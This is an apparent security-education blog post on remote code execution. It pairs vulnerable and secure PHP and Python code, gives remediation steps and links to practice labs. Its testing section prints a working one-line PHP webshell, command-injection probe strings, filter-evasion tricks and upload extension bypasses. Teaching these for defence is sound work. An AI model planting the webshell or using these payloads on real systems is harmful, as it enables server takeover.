---
cover:
  image: "cover.png"
  relative: true
title: "Remote Code Execution"
date: 2026-12-26
slug: "remote-code-execution"
categories: ["Remote Code Execution"]
author: "Bhagirath Saxena"
description: "Remote Code Execution explained: webshells via unrestricted file upload and OS command injection with filter evasion, why they are critical, and how to prevent them, with vulnerable vs secure code and labs."
summary: "Remote Code Execution explained: webshells via unrestricted file upload and OS command injection with filter evasion, why they are critical, and how to prevent them, with vulnerable vs secure code and labs."
ShowToc: true
TocOpen: false
---

## What is Remote Code Execution?

Remote Code Execution (RCE) is the ability to run arbitrary code or operating-system commands on the target server. It is the most severe class of web vulnerability: once an attacker executes commands, they can read every file, pivot into the internal network, and take full control of the host.

### Why It's Dangerous

- **Total compromise** — the attacker runs as your web process and can usually escalate from there.
- **Data breach + persistence** — exfiltrate everything and install backdoors.
- **Pivoting** — the server becomes a foothold into the rest of the environment.

## How Attackers Exploit It

The labs reach RCE by two classic routes: **unrestricted file upload** (plant a webshell) and **OS command injection** (inject into a shell command).

### Unrestricted file upload → webshell

An "upload a profile picture" feature that stores files in a web-served directory and doesn't verify type lets an attacker upload `shell.php` and then browse to it.

```php:vulnerable
// Trusts the client-supplied name/extension and saves into the web root.
$name = $_FILES['avatar']['name'];                 // "shell.php"
move_uploaded_file($_FILES['avatar']['tmp_name'], "uploads/" . $name);
// Attacker visits /uploads/shell.php?cmd=id
```

```php:secure
// Validate real content type, force a safe extension, random name, non-exec dir.
$allowed = ['image/jpeg' => 'jpg', 'image/png' => 'png'];
$mime = (new finfo(FILEINFO_MIME_TYPE))->file($_FILES['avatar']['tmp_name']);
if (!isset($allowed[$mime])) { http_response_code(400); exit('Images only'); }
$safe = bin2hex(random_bytes(16)) . '.' . $allowed[$mime];
move_uploaded_file($_FILES['avatar']['tmp_name'], "/var/app/uploads/$safe");
// Serve /var/app/uploads with execution disabled (no PHP handler).
```

### OS command injection (with filter evasion)

When input is placed into a shell command, metacharacters let the attacker append their own commands. The `netmon` lab shows **filter evasion** — when `cat` and `ls` are blocked, attackers use alternatives (`tac`, `more`, wildcards, quote insertion like `c""at`) to get around a blacklist.

```python:vulnerable
import os
os.system("ping -c 1 " + request.args['host'])     # host = 8.8.8.8; id
```

```python:secure
import subprocess, ipaddress
host = request.args['host']
ipaddress.ip_address(host)                          # reject anything that isn't an IP
subprocess.run(["ping", "-c", "1", host], timeout=5)  # argument list = no shell parsing
```

## Remediation

- Pass arguments as a **list to `exec`-family calls**; never build a shell string from input. Avoid `os.system`/`shell=True`.
- For uploads: verify **real content type**, assign a random name and safe extension, store **outside the web root** or in a directory where execution is disabled.
- Blacklists of commands/characters do not work — allowlist expected values instead.
- Run with least privilege, in a sandbox/container with restricted egress.

## Testing Methodology

RCE is usually reached one of two ways: a command-injection sink, or an unrestricted file upload that lands a webshell.

### Command injection

Find inputs passed to system commands (ping, host, dig, traceroute fields, PDF/image processors). Chain a command and look for execution:

```text
;id      |id      &&id      ||id
;whoami  ;uname -a
```

If `cat`/`ls` are blocked, read with alternatives — `tac`, `less`, `more`, `strings`, `nl`, `head`, `tail` — or break the word with quotes: `c'a't`.

### File upload → webshell

Upload a minimal PHP shell:

```php
<?php if (isset($_GET['cmd'])) { system($_GET['cmd']); } ?>
```

If a direct `.php` upload is blocked, intercept the request and bypass:

- **Filename** — `shell.jpg` → `shell.php` (or a double extension `shell.jpg.php`).
- **Content-Type** — `image/jpeg` → `application/x-httpd-php`.
- If still blocked, mark the filename as the fuzz position and brute-force extensions:

```text
.php .php3 .php4 .php5 .php7 .phtml .phtm .pht .phar .phpt .pgif .inc
.jpg.php .png.php .php%00.jpg .php%00.png
```

Then find where the file landed (copy the image link), open it, and run `?cmd=id` to confirm.

## Practice Labs

Hands-on labs for this category on the KrazePlanet platform:

- [RCE via Unrestricted File Upload — PHP Webshell as Avatar](/blogs/avatar/)
- [OS Command Injection](/blogs/diagnostics/)
- [RCE via Filter Evasion — cat and ls Blocked](/blogs/netmon/)
- [RCE via Unrestricted PHP File Upload (Profile Picture)](/blogs/techgames/)
